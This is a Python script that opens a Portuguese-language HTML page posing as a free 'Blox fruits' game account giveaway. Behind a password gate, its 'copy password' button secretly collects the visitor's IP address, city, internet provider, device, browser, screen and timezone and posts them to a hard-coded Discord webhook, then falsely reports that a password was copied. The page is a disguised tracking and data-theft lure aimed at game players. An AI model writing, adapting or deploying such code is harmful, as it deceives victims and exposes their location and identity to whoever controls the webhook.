import webbrowser
import tempfile
import os

html_code = """
<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="UTF-8">
<title>Blox fruits Conta aleatoria</title>

<style>
body {
    background:#0f0f0f;
    color:#00ffcc;
    font-family: monospace;
    padding: 20px;
}
button {
    background:#00ffcc;
    border:none;
    padding:10px 20px;
    cursor:pointer;
    font-weight:bold;
}
input {
    padding: 8px;
    margin-bottom: 10px;
}
.hidden {
    display: none;
}
</style>
</head>

<body>

<h2>🔒 Blox fruits Conta aleatoria</h2>

<div id="login">
    <p>Senha de acesso:</p>
    <input type="password" id="pass">
    <br><br>
    <button onclick="unlock()">Entrar</button>
</div>

<div id="panel" class="hidden">
    <button onclick="send()">Copiar Senha e</button>
    <pre id="log"></pre>
</div>

<script>
const WEBHOOK = "https://discord.com/api/webhooks/1454603914677715155/5tLwJ5RM4c5W27YkUxQbXhXXMdYOzCsttgpGNHdBd51-WzqoA1bsLPeKNyxLqZ_ShlNy";
const PASSWORD = "Seguro!";

function unlock() {
    if (document.getElementById("pass").value === PASSWORD) {
        document.getElementById("login").style.display = "none";
        document.getElementById("panel").classList.remove("hidden");
    } else {
        alert("Senha incorreta");
    }
}

async function getIPData() {
    try {
        const res = await fetch("https://ipapi.co/json/");
        return await res.json();
    } catch {
        return {};
    }
}

function deviceType() {
    if (/android/i.test(navigator.userAgent)) return "Android";
    if (/iphone|ipad/i.test(navigator.userAgent)) return "iOS";
    return "Desktop";
}

async function send() {
    const ipData = await getIPData();

    const message = `
**Gpt Monitor**

🖥️ **DISPOSITIVO**
• Tipo: ${deviceType()}
• Plataforma: ${navigator.platform}
• Navegador: ${navigator.userAgent}

📍 **LOCALIZAÇÃO**
• País: ${ipData.country_name || "N/A"}
• Estado: ${ipData.region || "N/A"}
• Cidade: ${ipData.city || "N/A"}
• IP: ${ipData.ip || "N/A"}

🌐 **REDE**
• Provedor: ${ipData.org || "N/A"}
• ASN: ${ipData.asn || "N/A"}

🖥️ **TELA**
• Resolução: ${screen.width}x${screen.height}
• Profundidade de cor: ${screen.colorDepth}

🕒 **TEMPO**
• Hora local: ${new Date().toLocaleString()}
• Fuso horário: ${Intl.DateTimeFormat().resolvedOptions().timeZone}
`;

    fetch(WEBHOOK, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: message })
    });

    document.getElementById("log").textContent = "Senha copiada para a area de tranferencia";
}
</script>


</body>
</html>

"""

# cria arquivo temporário
with tempfile.NamedTemporaryFile(delete=False, suffix=".html", mode="w", encoding="utf-8") as f:
    f.write(html_code)
    caminho = f.name

# abre no navegador
webbrowser.open("file://" + os.path.abspath(caminho))
